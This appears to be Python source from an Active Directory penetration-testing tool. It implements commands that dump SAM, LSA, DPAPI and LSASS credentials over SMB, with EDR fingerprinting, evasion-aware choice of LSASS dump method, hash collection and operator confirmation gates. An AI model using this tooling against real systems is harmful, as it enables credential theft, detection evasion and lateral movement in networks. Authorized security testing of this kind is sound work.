    """Offer a guided post-DA host dump campaign (SAM/LSA/DPAPI)."""
    marked_domain = mark_sensitive(domain, "domain")
    marked_username = mark_sensitive(username, "user")
    message = "\n".join(
        [
            "[bold]Host Credential Harvesting Campaign[/bold]",
            f"Domain: {marked_domain}",
            f"Identity: {marked_username}",
            "",
            "After Domain Admin access, this campaign helps uncover lateral movement paths that",
            "are usually missed in a first pass.",
            "",
            "[bold]Why it is high-value[/bold]",
            "- SAM dumps reveal local account hashes that may be reused across hosts.",
            "- LSA dumps reveal cached credentials and service secrets for pivoting.",
            "- DPAPI dumps reveal stored secrets that can unlock additional access.",
            "",
            "You can review and approve each dump type individually in the next prompts.",
        ]
    )
    print_panel(
        message,
        title="[bold cyan]Post-Compromise Discovery[/bold cyan]",
        border_style="cyan",
        expand=False,
    )

    if not _prompt_events.ask_as("dumps.run_ask_for_post_da_host_dumps", Confirm.ask)(
        "Start the host dump campaign now?",
        default=False
    ):
        print_info("Skipping host dump campaign.")
        return

    run_ask_for_dump_all_sam(
        shell,
        domain=domain,
        username=username,
        password=password,
    )
    run_ask_for_dump_all_lsa(
        shell,
        domain=domain,
        username=username,
        password=password,
    )
    run_ask_for_dump_all_dpapi(
        shell,
        domain=domain,
        username=username,
        password=password,
    )


def _build_dump_parser(prog: str) -> "ReplArgumentParser":
    """Shared flag grammar for the four SMB-dump commands.

    All four (``dump_lsa``, ``dump_lsass``, ``dump_sam``, ``dump_dpapi``) take
    the identical 5-field shape: domain, username, password, host, islocal.
    Extracted once so the flag surface cannot drift between the four call
    sites.
    """
    from adscan_internal.cli.repl_args import ReplArgumentParser

    parser = ReplArgumentParser(prog=prog, add_help=False)
    parser.add_argument("-d", "--domain", required=True)
    parser.add_argument("-u", "--username", required=True)
    parser.add_argument("-p", "--password", required=True)
    parser.add_argument("--host", required=True, help="Target host, or 'All' for every host in the domain.")
    parser.add_argument(
        "--islocal",
        required=True,
        choices=["true", "false"],
        help="'true' for a local dump, 'false' for remote.",
    )
    return parser


def run_do_dump_lsa(shell: Any, args: str) -> None:
    """
    Dumps the LSA credentials from specified hosts within a domain.

    Usage:
        dump_lsa <domain> <username> <password> <host> <islocal>
        dump_lsa -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>

    Both forms are permanently supported. In the flag form, a secret value
    starting with "-" needs the "=" spelling: --password=-Str0ngP@ss!

    The function dumps LSA credentials using the native async SMB path.
    Bulk targets are executed by the native async batch orchestrator.
    """
    from adscan_internal.cli.repl_args import parse_command_args

    usage = (
        "dump_lsa <domain> <username> <password> <host> <islocal>  |  "
        "dump_lsa -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>"
    )
    namespace = parse_command_args(
        tokens_source=args,
        legacy_field_order=("domain", "username", "password", "host", "islocal"),
        parser=_build_dump_parser("dump_lsa"),
        usage=usage,
    )
    if namespace is None:
        return
    run_dump_lsa(
        shell,
        domain=namespace.domain,
        username=namespace.username,
        password=namespace.password,
        host=namespace.host,
        islocal=namespace.islocal,
    )


def run_do_dump_lsass(shell: Any, args: str) -> None:
    """
    Dumps LSASS credentials from specified hosts within a domain.

    Usage:
        dump_lsass <domain> <username> <password> <host> <islocal>
        dump_lsass -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>

    Both forms are permanently supported. In the flag form, a secret value
    starting with "-" needs the "=" spelling: --password=-Str0ngP@ss!

    The function dumps LSASS via the native async SMB stack (PPL-aware backend
    selection: WerFaultSecure / SilentProcessExit / comsvcs / nanodump). Bulk
    targets are executed by the native async batch orchestrator.
    """
    from adscan_internal.cli.repl_args import parse_command_args

    usage = (
        "dump_lsass <domain> <username> <password> <host> <islocal>  |  "
        "dump_lsass -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>"
    )
    namespace = parse_command_args(
        tokens_source=args,
        legacy_field_order=("domain", "username", "password", "host", "islocal"),
        parser=_build_dump_parser("dump_lsass"),
        usage=usage,
    )
    if namespace is None:
        return
    run_dump_lsass(
        shell,
        domain=namespace.domain,
        host=namespace.host,
        username=namespace.username,
        password=namespace.password,
        islocal=namespace.islocal,
    )


def run_do_dump_sam(shell: Any, args: str) -> None:
    """
    Parses the given arguments and initiates the SAM credential dumping process.

    Usage:
        dump_sam <domain> <username> <password> <host> <islocal>
        dump_sam -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>

    Both forms are permanently supported. In the flag form, a secret value
    starting with "-" needs the "=" spelling: --password=-Str0ngP@ss!
    """
    from adscan_internal.cli.repl_args import parse_command_args

    usage = (
        "dump_sam <domain> <username> <password> <host> <islocal>  |  "
        "dump_sam -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>"
    )
    namespace = parse_command_args(
        tokens_source=args,
        legacy_field_order=("domain", "username", "password", "host", "islocal"),
        parser=_build_dump_parser("dump_sam"),
        usage=usage,
    )
    if namespace is None:
        return
    run_dump_sam(
        shell,
        domain=namespace.domain,
        username=namespace.username,
        password=namespace.password,
        host=namespace.host,
        islocal=namespace.islocal,
    )


def run_do_dump_dpapi(shell: Any, args: str) -> None:
    """
    Parses the given arguments and initiates the DPAPI credential dumping process.

    Usage:
        dump_dpapi <domain> <username> <password> <host> <islocal>
        dump_dpapi -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>

    Both forms are permanently supported. In the flag form, a secret value
    starting with "-" needs the "=" spelling: --password=-Str0ngP@ss!
    """
    from adscan_internal.cli.repl_args import parse_command_args

    usage = (
        "dump_dpapi <domain> <username> <password> <host> <islocal>  |  "
        "dump_dpapi -d <domain> -u <username> -p <password> --host <host> --islocal <true|false>"
    )
    namespace = parse_command_args(
        tokens_source=args,
        legacy_field_order=("domain", "username", "password", "host", "islocal"),
        parser=_build_dump_parser("dump_dpapi"),
        usage=usage,
    )
    if namespace is None:
        return
    run_dump_dpapi(
        shell,
        domain=namespace.domain,
        username=namespace.username,
        password=namespace.password,
        host=namespace.host,
        islocal=namespace.islocal,
    )


def run_ask_for_dump_lsass(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    host: str,
    islocal: str,
) -> None:
    """Prompt user to dump LSASS credentials from host.

    LSASS is the loudest Windows telemetry surface in the dump catalog
    (Sysmon 10, MDI/MDE \"suspicious LSASS access\", 4663 on lsass.exe).
    We render a full OPSEC disclosure panel first, then gate on an explicit
    host-name confirmation per tui-design Dialogs / severe-action policy.
    """
    marked_host = mark_sensitive(host, "hostname")
    _render_opsec_panel("lsass", target_label=str(marked_host))
    if _confirm_severe_lsass(str(marked_host), host):
        workspace_dir = _native_workspace_dir(shell, domain)
        with _temporary_dump_creds(
            shell, domain=domain, username=username, secret=password, islocal=islocal
        ):
            _run_native_async(
                run_intelligent_lsass_dump(
                    shell, host=host, domain=domain, workspace_dir=workspace_dir
                )
            )
    else:
        _CONSOLE.print(
            f"  [{_MUTED}]LSASS dump aborted at the OPSEC gate.[/{_MUTED}]"
        )


async def run_intelligent_lsass_dump(
    shell: Any,
    host: str,
    domain: str,
    workspace_dir: str,
    preferred_method: str | None = None,
    skip_fingerprint: bool = False,
) -> bool:
    """Intelligent LSASS dump: fingerprint → select method → dump → catch detection.

    Always fingerprints first (unless skip_fingerprint=True) so the operator sees
    host security posture and method rationale before any dump attempt starts.
    Returns True on success.
    """
    if not _dump_host_in_scope(shell, host, domain, "LSASS"):
        return False
    config = _build_smb_config_from_shell(shell, host, domain)
    intel = EdrIntelligence(workspace_dir)

    # Global EDR intelligence warnings from prior catches on other hosts
    prior_warnings: list[str] = []
    for method in _ALL_METHODS:
        prior_warnings.extend(intel.global_warnings_for_method(method.name))
    _render_global_edr_warnings(prior_warnings)

    _CONSOLE.print(
        f"\n[bold {_ICE}]◉  LSASS Dump[/bold {_ICE}]  [{_MUTED}]{host}[/{_MUTED}]\n"
    )

    # ── Phase 1: Fingerprint ──────────────────────────────────────────────────
    fp: HostFingerprint | None = None
    if not skip_fingerprint:
        with Progress(
            SpinnerColumn(style=_ICE),
            TextColumn(f"[{_MUTED}]Fingerprinting {host}...[/{_MUTED}]"),
            transient=True,
            console=_CONSOLE,
        ) as prog:
            prog.add_task("")
            # ``announce=False``: LSASS renders its own richer panel below,
            # which also shows the ranked extraction methods. The seam is
            # used for the observation itself, which it persists into the
            # per-host inventory the report and web CTEM read.
            fp = await probe_endpoint_posture(
                config,
                dump_label="LSASS",
                host=host,
                shell=shell,
                announce=False,
            )
        if fp is None:
            fp = HostFingerprint(target_ip=config.target_ip)

        if fp.detected_products:
            intel.record_host_products(
                config.target_ip,
                [(p.name, p.category) for p in fp.detected_products],
            )
        if fp.error:
            print_info_verbose(f"[lsass] fingerprint partial error: {fp.error}")

        ranked = LsassMethodSelector.rank(fp, intel)
        _render_fingerprint_panel(fp, ranked)

        # Pre-dump confirmation: operator confirms method (or picks a different one).
        chosen = _prompt_method_confirm(ranked)
        if chosen is None:
            return False
        preferred_method = chosen.name if chosen != ranked[0] else preferred_method

    # ── Phase 2: Dump (with live method-attempt feedback) ─────────────────────
    attempt: list[int] = [0]

    def _progress(step: str, detail: str) -> None:
        if step == "dump":
            attempt[0] += 1
            label = (
                f"[{_ICE}]⚡[/{_ICE}]" if attempt[0] == 1 else f"[{_AMBER}]↻[/{_AMBER}]"
            )
            _CONSOLE.print(f"  {label}  [{_MUTED}]{detail}[/{_MUTED}]")
        elif step == "catch":
            _CONSOLE.print(f"  [{_LAVA}]🚨  {detail}[/{_LAVA}]")

    _ranked_for_gate = ranked if fp is not None else []
    orchestrator = LsassDumpOrchestrator(scratch_dir="/tmp", progress_cb=_progress)
    result = await orchestrator.run(
        config=config,
        workspace_dir=workspace_dir,
        intel=intel,
        preferred_method=preferred_method,
        fp_override=fp,
        method_failed_cb=_make_method_failed_gate(_ranked_for_gate)
        if _ranked_for_gate
        else None,
    )

    if result.catch_detected and result.catch_product:
        _render_catch_alert(result.method_used, result.catch_product)

    # Stamp the defensive-posture context onto the DumpLSASS attack-step edge, at
    # the ONE join point where the dump outcome and the observed endpoint posture
    # coexist (the OrchestratorResult). ``_update_active_attack_graph_step_status``
    # merges the notes into the step details ONLY when a DumpLSASS attack-step is
    # active — so this is a no-op for a run outside an attack path (the REPL
    # `dump_*` commands, or `adscan execute dump_*`), which writes no
    # attack-graph edge, and the narrative stays attack-path-scoped by
    # construction. Best-effort: never let posture stamping break the dump flow.
    try:
        posture_notes = derive_lsass_posture_notes(result)
        updater = getattr(shell, "_update_active_attack_graph_step_status", None)
        if callable(updater):
            updater(
                domain=domain,
                status="success" if result.success else "attempted",
                notes=posture_notes,
            )
    except Exception as exc:  # noqa: BLE001 — posture stamping must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[lsass] posture-context stamp skipped: {exc}")
    # Record this attempt for the client's endpoint-defense section. Separate
    # from the edge stamp above, which is a no-op outside an attack path: this
    # covers the workbench and `adscan execute` runs too, which are exactly
    # where an operator tests one host against one product.
    try:
        record_attempt(
            shell,
            technique="DumpLSASS",
            domain=domain,
            host=host,
            fp=fp,
            outcome=outcome_for(
                success=result.success,
                # Interrupted only when EVERY realistic low-footprint method
                # met an active product and was cut off; a caught noisy method
                # alone never counts (Exposure-Validation positive control).
                interrupted_every_retry=lsass_interrupted_on_every_low_footprint_method(
                    result
                ),
            ),
            source_method=result.method_used or None,
        )
        record_endpoint_defense_for_domain(shell, domain)
    except Exception as exc:  # noqa: BLE001 — a record must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


    # ── Phase 3: Results ──────────────────────────────────────────────────────
    if result.success and result.dump_result:
        creds = result.dump_result.credentials
        _CONSOLE.print()

        display = DumpDisplay(console=_CONSOLE)

        # Phase 1: display only (Live active, no console prints allowed).
        display.start_credential_stream(
            f"LSASS  ·  {result.method_used}  ·  {len(creds)} creds"
        )
        for cred in creds:
            account = (
                f"{cred.domain}\\{cred.username}" if cred.domain else cred.username
            )
            secret = cred.nt_hash or cred.lm_hash or cred.sha1 or ""
            display.stream_credential(CredentialType.LSASS, account, secret)
        display.stop_credential_stream()

        # Phase 2: persist (Live stopped, verification + TGT panels render cleanly).
        saved = 0
        for cred in creds:
            secret = cred.nt_hash or cred.lm_hash or cred.sha1 or ""
            if cred.username and secret:
                try:
                    _persist_dumped_credential(
                        shell,
                        domain or cred.domain,
                        cred.username,
                        secret,
                        credential_origin="lsass_dump",
                    )
                    saved += 1
                except Exception as exc:
                    telemetry.capture_exception(exc)
                    print_exception(exception=exc)

        # Operator-facing cleanup summary only. The ledger record for each
        # remote artefact is written at the WRITE seam (the upload helper and
        # the download helper in native_dump_service / smb_transport), which is
        # the only place that knows the real path and the delete outcome.
        # Registering here as well would double-count every file in the client's
        # disclosure, and would miss every backend whose artefacts never reach
        # these two lists.
        dr = result.dump_result
        if dr.artifacts_cleaned or dr.artifacts_failed:
            total = len(dr.artifacts_cleaned) + len(dr.artifacts_failed)
            if dr.artifacts_failed:
                _CONSOLE.print(
                    f"  [{_LAVA}]✗[/{_LAVA}]  [{_MUTED}]Cleanup partial:  "
                    f"{len(dr.artifacts_cleaned)}/{total} artifacts removed  "
                    f"·  {len(dr.artifacts_failed)} left on target[/{_MUTED}]"
                )
            else:
                _CONSOLE.print(
                    f"  [{_ACID}]✓[/{_ACID}]  [{_MUTED}]Artifacts cleaned  "
                    f"({total}/{total})[/{_MUTED}]"
                )

        footer = RichText()
        footer.append("  method  ", style=_MUTED)
        footer.append(result.method_used, style=f"bold {_ACID}")
        footer.append("    saved  ", style=_MUTED)
        footer.append(str(saved), style=f"bold {_ACID}")
        if result.dump_result.dump_local_path:
            footer.append("    dump  ", style=_MUTED)
            footer.append(result.dump_result.dump_local_path, style=_MUTED)
        _CONSOLE.print(footer)
        _CONSOLE.print()
        return True

    _CONSOLE.print(
        Panel(
            (
                f"[bold {_LAVA}]No credentials recovered.[/bold {_LAVA}]\n"
                f"[{_MUTED}]  Reason   [/{_MUTED}] "
                f"[{_LAVA}]{result.error or 'All methods exhausted: no successful dump'}[/{_LAVA}]\n"
                f"[{_MUTED}]  Next     [/{_MUTED}] "
                f"[{_MUTED}]Try a different host, or run sam / lsa dumps which leave a smaller surface than LSASS.[/{_MUTED}]"
            ),
            title=f"[bold {_LAVA}]✗  LSASS Dump Failed[/bold {_LAVA}]",
            border_style=_LAVA,
            padding=(0, 1),
        )
    )
    return False
